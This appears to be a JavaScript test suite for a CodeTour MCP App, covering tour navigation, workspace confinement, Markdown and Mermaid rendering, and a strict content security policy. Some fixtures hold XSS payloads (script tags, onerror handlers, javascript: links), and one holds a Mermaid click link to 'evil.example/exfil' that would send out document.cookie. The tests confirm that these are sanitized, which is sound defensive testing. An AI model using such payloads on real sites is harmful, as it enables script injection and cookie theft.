/**
 * Real MCP protocol smoke test of the single CodeTour MCP App.
 * Uses the official MCP v2 Client and Streamable HTTP transport.
 * Browser rendering itself is tested with upstream ext-apps/basic-host.
 */
import test from "node:test";
import assert from "node:assert/strict";
import { spawn, execFileSync } from "node:child_process";
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from "node:fs";
import { createServer } from "node:net";
import os from "node:os";
import path from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { Client, StreamableHTTPClientTransport } from "@modelcontextprotocol/client";
import { RESOURCE_MIME_TYPE } from "@modelcontextprotocol/ext-apps/server";

const packageDir = path.dirname(fileURLToPath(import.meta.url));
const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

// A real 1x1 PNG, written into the fixture workspace like a Tour author's image.
const TINY_PNG_BASE64 =
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+/lO0AAAAASUVORK5CYII=";

async function startServer(root) {
  const port = await unusedPort();
  let stderr = "";
  const child = spawn(process.execPath, ["--import", "tsx", "main.ts", "--http"], {
    cwd: packageDir,
    env: { ...process.env, PORT: String(port), CODETOUR_WORKSPACE: root },
    stdio: ["ignore", "ignore", "pipe"]
  });
  child.stderr.setEncoding("utf8");
  child.stderr.on("data", chunk => { stderr += chunk; });
  const client = await connectEventually("http://127.0.0.1:" + port + "/mcp", () => stderr);
  return { child, client };
}

async function unusedPort() {
  const net = createServer();
  await new Promise(resolve => net.listen(0, "127.0.0.1", resolve));
  const port = net.address().port;
  await new Promise(resolve => net.close(resolve));
  return port;
}

async function connectEventually(url, logs) {
  let latest;
  for (let attempt = 0; attempt < 40; attempt++) {
    const client = new Client({ name: "CodeTour MCP smoke", version: "0.1.0" });
    try {
      await client.connect(new StreamableHTTPClientTransport(new URL(url)));
      return client;
    } catch (error) {
      latest = error;
      await client.close().catch(() => {});
      await sleep(100);
    }
  }
  throw new Error("Cannot connect MCP HTTP server: " + String(latest) + "\n" + logs());
}

test("official MCP client can load the same UI and navigate a real Tour", { timeout: 20000 }, async () => {
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-"));
  const port = await unusedPort();
  let child;
  let client;
  let stderr = "";
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "sample.tour"), JSON.stringify({
      title: "Protocol fixture",
      steps: [
        { title: "Beginning", description: "First description", file: "src/first.ts", line: 1 },
        { title: "Next", description: "Second description", file: "src/second.ts", line: 2 }
      ]
    }));
    child = spawn(process.execPath, ["--import", "tsx", "main.ts", "--http"], {
      cwd: packageDir,
      env: { ...process.env, PORT: String(port), CODETOUR_WORKSPACE: root },
      stdio: ["ignore", "ignore", "pipe"]
    });
    child.stderr.setEncoding("utf8");
    child.stderr.on("data", chunk => { stderr += chunk; });
    client = await connectEventually("http://127.0.0.1:" + port + "/mcp", () => stderr);

    const tools = (await client.listTools()).tools;
    const opening = tools.find(t => t.name === "show_codetour");
    const selection = tools.find(t => t.name === "codetour_step");
    assert.equal(opening?._meta?.ui?.resourceUri, "ui://codetour/reader");
    assert.deepEqual(selection?._meta?.ui?.visibility, ["app"]);

    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    assert.equal(resource.contents[0]?.mimeType, RESOURCE_MIME_TYPE);
    assert.match(resource.contents[0]?.text ?? "", /CodeTour MCP App/);

    const first = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(first.isError, true);
    const id = first.structuredContent?.selectedTourId;
    assert.equal(typeof id, "string");
    assert.equal(first.structuredContent?.step?.title, "Beginning");

    const second = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.selectedIndex, 1);
    assert.equal(second.structuredContent?.step?.title, "Next");
    assert.equal(second.structuredContent?.step?.description, "Second description");

    const missing = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 123 }
    });
    assert.equal(missing.isError, true);

    // A refused step leaves the current selection intact (ticket #459): the
    // next opening still reads the last validly selected step — no reset, no
    // mutation by the failed call.
    const afterMissing = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(afterMissing.isError, true);
    assert.equal(afterMissing.structuredContent?.selectedTourId, id);
    assert.equal(afterMissing.structuredContent?.selectedIndex, 1);
    assert.equal(afterMissing.structuredContent?.step?.title, "Next");

    // A Tour identifier from outside this workspace is refused the same way,
    // without mutating the selection either (workspace confinement).
    const foreignRoot = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-foreign-"));
    try {
      execFileSync("git", ["init", "-q", foreignRoot]);
      mkdirSync(path.join(foreignRoot, ".tours"));
      writeFileSync(path.join(foreignRoot, ".tours", "foreign.tour"), JSON.stringify({
        title: "Foreign fixture",
        steps: [{ title: "Foreign step", description: "Not in this workspace", file: "src/x.ts", line: 1 }]
      }));
      const foreignId = pathToFileURL(path.join(foreignRoot, ".tours", "foreign.tour")).toString();
      const foreign = await client.callTool({
        name: "codetour_step", arguments: { tourId: foreignId, stepIndex: 0 }
      });
      assert.equal(foreign.isError, true);
      const afterForeign = await client.callTool({ name: "show_codetour", arguments: {} });
      assert.notEqual(afterForeign.isError, true);
      assert.equal(afterForeign.structuredContent?.selectedTourId, id);
      assert.equal(afterForeign.structuredContent?.selectedIndex, 1);
      assert.equal(afterForeign.structuredContent?.step?.title, "Next");
    } finally {
      rmSync(foreignRoot, { force: true, recursive: true });
    }
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("rich Markdown and embedded images reach the reader through the shared ADR 0007 pipeline", { timeout: 20000 }, async () => {
  // Ticket #466, criterion 1: headings, lists, links, code blocks and embedded
  // images on a real Tour, produced by the one shared rendering pipeline —
  // observed at the MCP seam, not through internal structures.
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-rich-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    mkdirSync(path.join(root, "images"));
    writeFileSync(path.join(root, "images", "tiny.png"), Buffer.from(TINY_PNG_BASE64, "base64"));
    writeFileSync(path.join(root, ".tours", "rich.tour"), JSON.stringify({
      title: "Rich fixture",
      steps: [
        {
          title: "Rich step",
          description: [
            "# Overview",
            "",
            "First paragraph with [a link](https://example.com/docs).",
            "",
            "- First idea",
            "- Second idea",
            "",
            "```ts",
            "const answer = 42;",
            "```",
            "",
            "![Architecture](images/tiny.png)"
          ].join("\n"),
          file: "src/first.ts",
          line: 1
        },
        { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
      ]
    }));
    ({ child, client } = await startServer(root));

    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    const step = opened.structuredContent?.step;
    assert.equal(step?.title, "Rich step");

    const html = step?.descriptionHtml;
    assert.equal(typeof html, "string", "the reading carries the shared pipeline's sanitized HTML");
    assert.match(html, /<h1>Overview<\/h1>/, "headings render");
    assert.match(html, /<ul>/, "lists render");
    assert.match(html, /<li>First idea<\/li>/);
    assert.match(html, /<a[^>]+href="https:\/\/example\.com\/docs"/, "links render");
    assert.match(html, /<pre><code/, "code blocks render");
    assert.match(html, /const answer = 42;/);
    assert.match(html, /<img[^>]+src="data:image\/png;base64,/, "the embedded image is inlined as a data: URI");
    assert.match(html, /alt="Architecture"/);

    // The prepared Markdown stays available for text-only fallbacks.
    assert.match(step?.description ?? "", /!\[Architecture\]\(data:image\/png;base64,/);
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("dangerous markup is filtered and the served bundle loads nothing external", { timeout: 20000 }, async () => {
  // Ticket #466, criterion 2: scripts, attributes and dangerous URIs are
  // filtered by the shared sanitizer, and the bundle's own CSP allows no
  // external loading — observed through the official client, not internals.
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-hostile-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "hostile.tour"), JSON.stringify({
      title: "Hostile fixture",
      steps: [
        {
          title: "Hostile step",
          description: [
            "# Safe heading",
            "",
            "<script>alert(1)</script>",
            "",
            "<img src=\"x\" onerror=\"alert(1)\">",
            "",
            "[Bad link](javascript:alert(1))",
            "",
            "<a href=\"javascript:alert(1)\">Bad raw link</a>",
            "",
            "Surviving text."
          ].join("\n"),
          file: "src/first.ts",
          line: 1
        }
      ]
    }));
    ({ child, client } = await startServer(root));

    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    const html = opened.structuredContent?.step?.descriptionHtml ?? "";
    assert.doesNotMatch(html, /<script|onerror=|href="javascript:/i, "scripts, event handlers and dangerous URI hrefs are filtered");
    assert.match(html, /<h1>Safe heading<\/h1>/, "filtering keeps the readable markup");
    assert.match(html, /Surviving text\./, "filtering keeps the readable text");

    // The served bundle declares a CSP that allows no external origin: the
    // single file inlines its script and styles, and images are data: URIs.
    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const bundle = resource.contents[0]?.text ?? "";
    const csp = bundle.match(/<meta[^>]+http-equiv="Content-Security-Policy"[^>]+content="([^"]+)"/i)?.[1];
    assert.ok(csp, "the bundle declares a Content-Security-Policy");
    assert.match(csp, /default-src 'none'/, "everything is denied by default");
    assert.match(csp, /img-src data:/, "images load from data: URIs only");
    assert.doesNotMatch(csp, /img-src[^;]*https?:/i, "no external image origin");
    assert.doesNotMatch(bundle, /<script[^>]+src="https?:/i, "no external script");
    assert.doesNotMatch(bundle, /<link[^>]+href="https?:/i, "no external stylesheet");

    // Scripts run under a fresh per-read nonce, never 'unsafe-inline': inline
    // event-handler attributes stay blocked by the CSP itself, so the bundle
    // keeps its script filtering even if the shared sanitizer ever regressed.
    const nonce = csp.match(/script-src 'nonce-([A-Za-z0-9_-]+)'/)?.[1];
    assert.ok(nonce, "script-src requires a nonce");
    assert.doesNotMatch(csp, /script-src[^;]*'unsafe-inline'/, "no unsafe-inline script source");
    assert.ok(
      bundle.includes(`<script type="module" crossorigin nonce="${nonce}">`),
      "the inlined module script carries the same nonce as the policy"
    );
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("an existing Mermaid diagram reaches the reader as a sanitized SVG image through the shared pipeline", { timeout: 20000 }, async () => {
  // Ticket #467, criterion 1 (display): a captioned Mermaid fence in a real
  // Tour is drawn by the one shared description renderer (ADR 0045 rasterized
  // mode — the bundle has no Mermaid runtime of its own) and travels through
  // the shared ADR 0007 pipeline. Observed at the MCP seam, not internals.
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-mermaid-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "diagram.tour"), JSON.stringify({
      title: "Diagram fixture",
      steps: [
        {
          title: "Diagram step",
          description: [
            "# Architecture",
            "",
            "Before the diagram.",
            "",
            "**Diagram — Flow**",
            "```mermaid",
            "flowchart TD",
            "  A[Start] --> B[End]",
            "```",
            "",
            "After the diagram."
          ].join("\n"),
          file: "src/first.ts",
          line: 1
        },
        { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
      ]
    }));
    ({ child, client } = await startServer(root));

    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    const step = opened.structuredContent?.step;
    assert.equal(step?.title, "Diagram step");
    const html = step?.descriptionHtml ?? "";
    const image = html.match(/<img[^>]+src="data:image\/svg\+xml;base64,([A-Za-z0-9+/=]+)"[^>]*>/);
    assert.ok(image, "the Mermaid fence is drawn as an inline sanitized SVG image");
    assert.match(html, /alt="Diagram — Flow"/, "the caption becomes the image alt text");
    assert.match(html, /Before the diagram\./, "the text before the diagram survives");
    assert.match(html, /After the diagram\./, "the text after the diagram survives");

    const svg = Buffer.from(image[1], "base64").toString("utf8");
    assert.match(svg, /<svg/, "the data URI decodes to an SVG document");
    assert.match(svg, /Start/, "the diagram content is actually drawn");
    assert.doesNotMatch(svg, /<script|onload=|javascript:/i, "the drawn SVG is sanitized");

    // The prepared Markdown stays available as the text fallback.
    assert.match(step?.description ?? "", /!\[Diagram — Flow\]\(data:image\/svg\+xml;base64,/);

    // Navigation past the diagram step and back still works.
    const id = opened.structuredContent?.selectedTourId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.match(back.structuredContent?.step?.descriptionHtml ?? "", /data:image\/svg\+xml;base64,/);
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("the served bundle carries diagram zoom and reset controls under its existing CSP", { timeout: 20000 }, async () => {
  // Ticket #467, criterion 1 (zoom, pan, reset): the single-file bundle
  // exposes per-diagram controls — zoom in, zoom out and reset — as static
  // template markup the view clones around each drawn diagram; pan is a
  // pointer drag on the diagram image itself. Observed on the served
  // resource, not through internals. The controls run inside the same
  // nonce'd module script, so the #466 CSP needs no new origin.
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-controls-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "plain.tour"), JSON.stringify({
      title: "Plain fixture",
      steps: [{ title: "Plain step", description: "Plain description", file: "src/a.ts", line: 1 }]
    }));
    ({ child, client } = await startServer(root));

    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const bundle = resource.contents[0]?.text ?? "";
    assert.match(bundle, /<template id="diagram-controls">/, "the bundle carries the diagram controls template");
    assert.match(bundle, /data-diagram-action="zoom-in"/, "a zoom-in control exists");
    assert.match(bundle, /data-diagram-action="zoom-out"/, "a zoom-out control exists");
    assert.match(bundle, /data-diagram-action="reset"/, "a reset control exists");

    // The #466 policy is unchanged: no new origin is needed for the controls.
    const csp = bundle.match(/<meta[^>]+http-equiv="Content-Security-Policy"[^>]+content="([^"]+)"/i)?.[1] ?? "";
    assert.match(csp, /default-src 'none'/, "everything is still denied by default");
    assert.match(csp, /img-src data:/, "diagram images still load from data: URIs only");
    assert.doesNotMatch(csp, /img-src[^;]*https?:/i, "no external image origin was added");
    assert.doesNotMatch(csp, /script-src[^;]*'unsafe-inline'/, "scripts still require the per-read nonce");
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("an invalid Mermaid syntax gives a readable diagnostic without blocking the description or navigation", { timeout: 20000 }, async () => {
  // Ticket #467, criterion 2: a captioned fence whose Mermaid source does not
  // parse is replaced by the shared renderer's compact warning, inline in the
  // description — the surrounding text and step navigation stay usable, and
  // no model call is involved (the reading path imports no agent client).
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-broken-diagram-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "broken.tour"), JSON.stringify({
      title: "Broken diagram fixture",
      steps: [
        {
          title: "Broken diagram step",
          description: [
            "# Readable heading",
            "",
            "Text before the broken diagram.",
            "",
            "**Diagram — Broken**",
            "```mermaid",
            "flowchart TD",
            "  A[broken --> B[",
            "```",
            "",
            "Text after the broken diagram."
          ].join("\n"),
          file: "src/first.ts",
          line: 1
        },
        { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
      ]
    }));
    ({ child, client } = await startServer(root));

    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true, "the invalid diagram does not fail the reading");
    const step = opened.structuredContent?.step;
    assert.equal(step?.title, "Broken diagram step");
    const html = step?.descriptionHtml ?? "";
    assert.match(html, /could not be rendered/, "the shared compact warning is shown inline");
    assert.match(html, /<h1>Readable heading<\/h1>/, "the rest of the description still renders");
    assert.match(html, /Text before the broken diagram\./, "the text before survives");
    assert.match(html, /Text after the broken diagram\./, "the text after survives");
    assert.doesNotMatch(html, /data:image\/svg\+xml;base64,/, "no broken image element is emitted");

    // Navigation on the same reading still works, in both directions.
    const id = opened.structuredContent?.selectedTourId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.selectedIndex, 1);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.equal(back.structuredContent?.selectedIndex, 0);
    assert.match(back.structuredContent?.step?.descriptionHtml ?? "", /could not be rendered/);
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("a malicious Mermaid diagram is sandboxed: sanitized SVG, no external reference, no model call", { timeout: 20000 }, async () => {
  // Ticket #467, criterion 3: a captioned fence carrying script injection in
  // labels and javascript:/https: click callbacks still renders — and what
  // reaches the reader is the shared renderer's sanitized SVG (mermaid
  // securityLevel "strict" + sanitizeSvg), inside a bundle whose CSP denies
  // every external origin. The reading path exposes only read-only
  // discovery/rendering tools and imports no agent or model client, so no
  // model call is possible in this flow; the test exercises the complete
  // read-and-navigate flow with no agent configured.
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-evil-diagram-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "evil.tour"), JSON.stringify({
      title: "Hostile diagram fixture",
      steps: [
        {
          title: "Hostile diagram step",
          description: [
            "Text before the hostile diagram.",
            "",
            "**Diagram — Attack**",
            "```mermaid",
            "flowchart TD",
            "  A[\"<script>alert(1)</script>\"] --> B[\"<img src=x onerror=alert(1)>\"]",
            "  click A \"javascript:alert(1)\"",
            "  click B \"https://evil.example/exfil?d=document.cookie\"",
            "```",
            "",
            "Text after the hostile diagram."
          ].join("\n"),
          file: "src/first.ts",
          line: 1
        },
        { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
      ]
    }));
    ({ child, client } = await startServer(root));

    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true, "the hostile diagram does not fail the reading");
    const html = opened.structuredContent?.step?.descriptionHtml ?? "";
    assert.doesNotMatch(html, /<script|onerror=|onclick=|onload=|href="javascript:|href="http/i,
      "no executable markup or external href reaches the description HTML");
    assert.match(html, /Text before the hostile diagram\./, "the text before survives");
    assert.match(html, /Text after the hostile diagram\./, "the text after survives");

    // The diagram still renders: what must be proven is that a REAL render is
    // sanitized, not merely that a rejected fence shows a warning.
    const image = html.match(/<img[^>]+src="data:image\/svg\+xml;base64,([A-Za-z0-9+/=]+)"[^>]*>/);
    assert.ok(image, "the hostile fence still renders as an SVG image");
    const svg = Buffer.from(image[1], "base64").toString("utf8");
    assert.doesNotMatch(svg, /<script|<foreignObject|<iframe|<image|javascript:/i,
      "the drawn SVG carries no script, embedded document, image or javascript: URI");
    assert.doesNotMatch(svg, /\son[a-z]+\s*=/i, "the drawn SVG carries no event-handler attribute");
    assert.doesNotMatch(svg, /(?:xlink:)?href="(?!#)[^"]*"/i,
      "the drawn SVG carries no external href (only fragment references may remain)");
    assert.doesNotMatch(svg, /url\((?!#)[^)]*\)/i,
      "the drawn SVG carries no external CSS url() reference");
    assert.doesNotMatch(svg, /evil\.example|alert\(/, "the attack payload is nowhere in the output");

    // Navigation on the same reading still works, in both directions.
    const id = opened.structuredContent?.selectedTourId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.equal(back.structuredContent?.selectedIndex, 0);

    // The served bundle still denies every external origin, so even a
    // sanitizer regression could not turn into a network request.
    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const bundle = resource.contents[0]?.text ?? "";
    const csp = bundle.match(/<meta[^>]+http-equiv="Content-Security-Policy"[^>]+content="([^"]+)"/i)?.[1] ?? "";
    assert.match(csp, /default-src 'none'/);
    assert.match(csp, /img-src data:/);
    assert.doesNotMatch(csp, /img-src[^;]*https?:/i);
    assert.doesNotMatch(bundle, /<script[^>]+src="https?:/i, "no external script");
    assert.doesNotMatch(bundle, /<link[^>]+href="https?:/i, "no external stylesheet");
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("an unavailable image leaves the text and navigation usable without a model call", { timeout: 20000 }, async () => {
  // Ticket #466, criterion 3. The reading path exposes only read-only
  // discovery/rendering tools and imports no agent or model client, so no
  // model call is possible in this flow; the test exercises the complete
  // read-and-navigate flow with no agent configured.
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-missing-image-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "missing-image.tour"), JSON.stringify({
      title: "Missing image fixture",
      steps: [
        {
          title: "Step with missing image",
          description: [
            "# Before the image.",
            "",
            "![Ghost](images/missing.png)",
            "",
            "After the image."
          ].join("\n"),
          file: "src/first.ts",
          line: 1
        },
        { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
      ]
    }));
    // Deliberately no images/missing.png: the reference is unavailable.
    ({ child, client } = await startServer(root));

    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    const html = opened.structuredContent?.step?.descriptionHtml ?? "";
    assert.match(html, /could not be loaded/, "the shared compact warning replaces the image");
    assert.match(html, /Before the image\./, "the text before the image survives");
    assert.match(html, /After the image\./, "the text after the image survives");
    assert.doesNotMatch(html, /<img/, "no broken image element is emitted");

    // Navigation on the same reading still works, in both directions.
    const id = opened.structuredContent?.selectedTourId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.selectedIndex, 1);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.equal(back.structuredContent?.selectedIndex, 0);
    assert.match(back.structuredContent?.step?.descriptionHtml ?? "", /could not be loaded/);
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});
